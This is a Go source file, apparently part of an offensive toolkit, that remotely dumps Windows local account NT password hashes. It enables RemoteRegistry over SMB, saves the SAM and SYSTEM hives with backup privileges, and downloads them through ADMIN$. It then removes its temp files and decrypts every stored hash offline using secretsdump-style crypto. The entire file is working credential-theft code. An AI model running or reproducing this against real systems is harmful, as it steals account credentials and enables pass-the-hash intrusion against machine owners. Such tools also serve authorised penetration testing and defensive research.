// Package secrets dumps local Windows secrets (SAM hashes) over SMB.
//
// The SAM subtree is readable only by SYSTEM even for admins, so values cannot
// be read directly over MS-RRP. Instead we save the SAM and SYSTEM hives to the
// target disk with BaseRegSaveKey (backup semantics), download them over SMB,
// then parse and decrypt offline. Crypto ported from impacket's secretsdump
// (SAMHashes), MIT/Apache-licensed.
package secrets

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/des"
	"crypto/md5"
	"crypto/rc4"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"math/rand"
	"strconv"
	"strings"
	"unicode/utf16"

	winreg "github.com/TheManticoreProject/Manticore/network/dcerpc/interfaces/338cd001-2244-31f1-aaaa-900038001003/1.0"
	winregfunctions "github.com/TheManticoreProject/Manticore/network/dcerpc/interfaces/338cd001-2244-31f1-aaaa-900038001003/1.0/functions"
	"github.com/TheManticoreProject/Manticore/network/dcerpc/ndr"
	dcerpcclient "github.com/TheManticoreProject/Manticore/network/dcerpc/v5/client"
	msdtyp "github.com/TheManticoreProject/Manticore/windows/ms-dtyp"
	regf "github.com/TheManticoreProject/Manticore/windows/registry/regf"

	"github.com/0xbbuddha/GoFenrir/modules/smb/spider"
	gofenrirsmb "github.com/0xbbuddha/GoFenrir/protocols/smb"
)

// SAMHash is one decrypted local account hash.
type SAMHash struct {
	Username string
	RID      uint32
	NTHash   string // 32 hex chars
}

var (
	qwerty = []byte("!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%\x00")
	digits = []byte("0123456789012345678901234567890123456789\x00")
	// permutation applied to the 16-byte scrambled key from SYSTEM\...\Lsa class names
	bootKeyPerm = [16]int{8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7}
)

// DumpSAM retrieves and decrypts local SAM NT hashes. Requires local admin.
func DumpSAM(session *gofenrirsmb.Session) ([]SAMHash, error) {
	cleanup, err := enableRemoteRegistry(session)
	if err != nil {
		return nil, fmt.Errorf("enable RemoteRegistry: %w", err)
	}
	defer cleanup()

	systemHive, err := retrieveHive(session, "SYSTEM")
	if err != nil {
		return nil, fmt.Errorf("save SYSTEM hive: %w", err)
	}
	samHive, err := retrieveHive(session, "SAM")
	if err != nil {
		return nil, fmt.Errorf("save SAM hive: %w", err)
	}

	bootKey, err := bootKeyFromSystem(systemHive)
	if err != nil {
		return nil, fmt.Errorf("boot key: %w", err)
	}
	hbk, err := hashedBootKey(samHive, bootKey)
	if err != nil {
		return nil, fmt.Errorf("hashed boot key: %w", err)
	}
	return dumpUsers(samHive, hbk)
}

// retrieveHive saves HKLM\<name> to a temp file on the target via MS-RRP,
// downloads it over ADMIN$, and deletes the temp file.
func retrieveHive(session *gofenrirsmb.Session, name string) ([]byte, error) {
	if err := session.TreeConnect("IPC$"); err != nil {
		return nil, fmt.Errorf("IPC$: %w", err)
	}
	transport, err := session.Client.RPCTransport(winreg.PipeName)
	if err != nil {
		return nil, fmt.Errorf("open winreg pipe: %w", err)
	}
	rpc := dcerpcclient.NewClient(transport)
	if err := rpc.Bind(winreg.SyntaxID()); err != nil {
		return nil, fmt.Errorf("winreg bind: %w", err)
	}
	hklm, err := winregfunctions.OpenLocalMachine(rpc, nil, ndr.DWORD(winreg.KeyRead))
	if err != nil {
		rpc.Close()
		return nil, fmt.Errorf("OpenLocalMachine: %w", err)
	}
	// Open with backup semantics (REG_OPTION_BACKUP_RESTORE): HKLM\SECURITY (and
	// SAM subkeys) have no admin ACE, so a normal open is denied; a backup handle
	// relies on SeBackupPrivilege instead, which RegSaveKey needs anyway.
	const regOptionBackupRestore = 0x00000004
	hkey, _, err := winregfunctions.BaseRegCreateKey(rpc, hklm,
		msdtyp.NewUnicodeString(name+"\x00"), msdtyp.NewUnicodeString(""),
		ndr.DWORD(regOptionBackupRestore), ndr.DWORD(winreg.KeyRead), nil, nil)
	if err != nil {
		winregfunctions.BaseRegCloseKey(rpc, hklm)
		rpc.Close()
		return nil, fmt.Errorf("open %s: %w", name, err)
	}

	tmp := randName() + ".tmp"
	saveErr := winregfunctions.BaseRegSaveKey(rpc, hkey, msdtyp.NewUnicodeString(tmp+"\x00"), nil)
	winregfunctions.BaseRegCloseKey(rpc, hkey)
	winregfunctions.BaseRegCloseKey(rpc, hklm)
	rpc.Close()
	if saveErr != nil {
		return nil, fmt.Errorf("RegSaveKey (need local admin): %w", saveErr)
	}

	// RegSaveKey writes relative to %SystemRoot%\System32; ADMIN$ maps to %SystemRoot%.
	remote := `System32\` + tmp
	data, err := spider.ReadFile(session, "ADMIN$", remote)
	// Best-effort cleanup regardless of read outcome.
	if e := session.Client.TreeConnect("ADMIN$"); e == nil {
		session.Client.DeleteFile(remote)
	}
	if err != nil {
		return nil, fmt.Errorf("download hive: %w", err)
	}
	if len(data) == 0 {
		return nil, fmt.Errorf("downloaded hive is empty")
	}
	return data, nil
}

func randName() string {
	const charset = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, 8)
	for i := range b {
		b[i] = charset[rand.Intn(len(charset))]
	}
	return string(b)
}

// bootKeyFromSystem derives the 16-byte boot key from a SYSTEM hive.
func bootKeyFromSystem(hiveBytes []byte) ([]byte, error) {
	h, err := regf.OpenBytes(hiveBytes)
	if err != nil {
		return nil, err
	}
	_, sel, err := h.GetValue("Select", "Current")
	if err != nil || len(sel) < 4 {
		return nil, fmt.Errorf("read Select\\Current: %w", err)
	}
	cs := fmt.Sprintf("ControlSet%03d", binary.LittleEndian.Uint32(sel))

	var scrambledHex string
	for _, key := range []string{"JD", "Skew1", "GBG", "Data"} {
		class, err := h.GetClass(cs + `\Control\Lsa\` + key)
		if err != nil {
			return nil, fmt.Errorf("class %s: %w", key, err)
		}
		scrambledHex += decodeClass(class)
	}
	scrambled, err := hex.DecodeString(scrambledHex)
	if err != nil || len(scrambled) != 16 {
		return nil, fmt.Errorf("bad scrambled boot key %q", scrambledHex)
	}
	bootKey := make([]byte, 16)
	for i := 0; i < 16; i++ {
		bootKey[i] = scrambled[bootKeyPerm[i]]
	}
	return bootKey, nil
}

// decodeClass turns a hive class value (stored as UTF-16LE hex text) into its
// ASCII hex string. Some parsers already return decoded text; handle both.
func decodeClass(class []byte) string {
	if len(class) >= 2 && len(class)%2 == 0 && class[1] == 0 {
		u := make([]uint16, len(class)/2)
		for i := range u {
			u[i] = binary.LittleEndian.Uint16(class[i*2:])
		}
		return string(utf16.Decode(u))
	}
	return string(class)
}

// hashedBootKey derives the hashed boot key from a SAM hive and the boot key.
func hashedBootKey(samBytes, bootKey []byte) ([]byte, error) {
	h, err := regf.OpenBytes(samBytes)
	if err != nil {
		return nil, err
	}
	_, f, err := h.GetValue(`SAM\Domains\Account`, "F")
	if err != nil || len(f) < 0x68+1 {
		return nil, fmt.Errorf("read Account\\F: %w", err)
	}
	key0 := f[0x68:]

	switch key0[0] {
	case 0x01: // legacy RC4
		if len(key0) < 56 {
			return nil, fmt.Errorf("short RC4 SAM_KEY_DATA")
		}
		salt := key0[8:24]
		encKey := key0[24:40]
		checkSum := key0[40:56]
		rc4Key := md5sum(salt, qwerty, bootKey, digits)
		hbk := rc4xor(rc4Key, append(append([]byte{}, encKey...), checkSum...))
		if string(md5sum(hbk[:16], digits, hbk[:16], qwerty)) != string(hbk[16:]) {
			return nil, fmt.Errorf("hashed boot key checksum failed (syskey startup password in use?)")
		}
		return hbk, nil
	case 0x02: // AES
		if len(key0) < 32 {
			return nil, fmt.Errorf("short AES SAM_KEY_DATA")
		}
		dataLen := binary.LittleEndian.Uint32(key0[12:16])
		salt := key0[16:32]
		data := key0[32:]
		if int(dataLen) > len(data) {
			return nil, fmt.Errorf("AES SAM key data length out of range")
		}
		return decryptAESCBC(bootKey, data[:dataLen], salt)
	default:
		return nil, fmt.Errorf("unknown SAM key revision %d", key0[0])
	}
}

// dumpUsers walks the RID subkeys and decrypts each NT hash.
func dumpUsers(samBytes, hbk []byte) ([]SAMHash, error) {
	h, err := regf.OpenBytes(samBytes)
	if err != nil {
		return nil, err
	}
	const usersKey = `SAM\Domains\Account\Users`
	rids, err := h.EnumKey(usersKey)
	if err != nil {
		return nil, fmt.Errorf("enum users: %w", err)
	}

	var out []SAMHash
	for _, rid := range rids {
		if rid == "Names" {
			continue
		}
		ridN, err := strconv.ParseUint(rid, 16, 32)
		if err != nil {
			continue
		}
		_, v, err := h.GetValue(usersKey+`\`+rid, "V")
		if err != nil || len(v) < 0xCC {
			continue
		}
		hash, err := decryptUserHash(v, uint32(ridN), hbk)
		if err != nil || hash == "" {
			continue
		}
		out = append(out, SAMHash{Username: userName(v), RID: uint32(ridN), NTHash: hash})
	}
	return out, nil
}

// USER_ACCOUNT_V header offsets (little-endian uint32), with the variable Data
// region starting at 0xCC. Stored offsets are relative to Data.
const (
	vNameOffset   = 0x0C
	vNameLength   = 0x10
	vNTHashOffset = 0xA8
	vNTHashLength = 0xAC
	vDataStart    = 0xCC
)

func userName(v []byte) string {
	off := le32(v, vNameOffset)
	ln := le32(v, vNameLength)
	data := v[vDataStart:]
	if int(off)+int(ln) > len(data) {
		return ""
	}
	return decodeUTF16LE(data[off : off+ln])
}

func decryptUserHash(v []byte, rid uint32, hbk []byte) (string, error) {
	off := le32(v, vNTHashOffset)
	ln := le32(v, vNTHashLength)
	if ln == 0 {
		return "", nil // no hash stored
	}
	data := v[vDataStart:]
	if int(off)+int(ln) > len(data) {
		return "", fmt.Errorf("NT hash out of range")
	}
	blob := data[off : off+ln]
	if len(blob) < 3 {
		return "", fmt.Errorf("NT hash blob too short")
	}

	var key []byte // the 16-byte DES-wrapped value
	if blob[2] == 0x01 {
		// old style SAM_HASH: PekID(2) Revision(2) Hash(16)
		if len(blob) < 20 {
			return "", fmt.Errorf("short SAM_HASH")
		}
		rc4Key := md5sum(hbk[:16], le32bytes(rid), []byte("NTPASSWORD\x00"))
		key = rc4xor(rc4Key, blob[4:20])
	} else {
		// new style SAM_HASH_AES: PekID(2) Revision(2) DataOffset(4) Salt(16) Hash(:)
		if len(blob) < 24 {
			return "", fmt.Errorf("short SAM_HASH_AES")
		}
		salt := blob[8:24]
		dec, err := decryptAESCBC(hbk[:16], blob[24:], salt)
		if err != nil {
			return "", err
		}
		if len(dec) < 16 {
			return "", fmt.Errorf("short AES hash")
		}
		key = dec[:16]
	}

	nt, err := desUnwrap(rid, key)
	if err != nil {
		return "", err
	}
	return hex.EncodeToString(nt), nil
}

// desUnwrap decrypts the 16-byte value with the two RID-derived DES keys.
func desUnwrap(rid uint32, key []byte) ([]byte, error) {
	k1, k2 := deriveRIDKeys(rid)
	c1, err := des.NewCipher(k1)
	if err != nil {
		return nil, err
	}
	c2, err := des.NewCipher(k2)
	if err != nil {
		return nil, err
	}
	out := make([]byte, 16)
	c1.Decrypt(out[:8], key[:8])
	c2.Decrypt(out[8:], key[8:16])
	return out, nil
}

// deriveRIDKeys builds the two 8-byte DES keys from a RID (MS-SAMR 2.2.11.1.3).
func deriveRIDKeys(rid uint32) ([]byte, []byte) {
	k := le32bytes(rid)
	k1 := []byte{k[0], k[1], k[2], k[3], k[0], k[1], k[2]}
	k2 := []byte{k[3], k[0], k[1], k[2], k[3], k[0], k[1]}
	return transformKey(k1), transformKey(k2)
}

// transformKey expands a 7-byte key into an 8-byte DES key (MS-SAMR 5.1.3).
func transformKey(in []byte) []byte {
	out := make([]byte, 8)
	out[0] = in[0] >> 1
	out[1] = ((in[0] & 0x01) << 6) | (in[1] >> 2)
	out[2] = ((in[1] & 0x03) << 5) | (in[2] >> 3)
	out[3] = ((in[2] & 0x07) << 4) | (in[3] >> 4)
	out[4] = ((in[3] & 0x0F) << 3) | (in[4] >> 5)
	out[5] = ((in[4] & 0x1F) << 2) | (in[5] >> 6)
	out[6] = ((in[5] & 0x3F) << 1) | (in[6] >> 7)
	out[7] = in[6] & 0x7F
	for i := range out {
		out[i] = (out[i] << 1) & 0xfe
	}
	return out
}

func decryptAESCBC(key, ciphertext, iv []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	// Pad to the AES block size (impacket zero-pads the final short block).
	buf := ciphertext
	if rem := len(buf) % aes.BlockSize; rem != 0 {
		buf = append(append([]byte{}, buf...), make([]byte, aes.BlockSize-rem)...)
	}
	out := make([]byte, len(buf))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(out, buf)
	return out, nil
}

func rc4xor(key, data []byte) []byte {
	c, _ := rc4.NewCipher(key)
	out := make([]byte, len(data))
	c.XORKeyStream(out, data)
	return out
}

func md5sum(parts ...[]byte) []byte {
	h := md5.New()
	for _, p := range parts {
		h.Write(p)
	}
	return h.Sum(nil)
}

func le32(b []byte, off int) uint32 { return binary.LittleEndian.Uint32(b[off : off+4]) }
func le32bytes(v uint32) []byte     { b := make([]byte, 4); binary.LittleEndian.PutUint32(b, v); return b }

func decodeUTF16LE(b []byte) string {
	u := make([]uint16, len(b)/2)
	for i := range u {
		u[i] = binary.LittleEndian.Uint16(b[i*2:])
	}
	return strings.TrimRight(string(utf16.Decode(u)), "\x00")
}
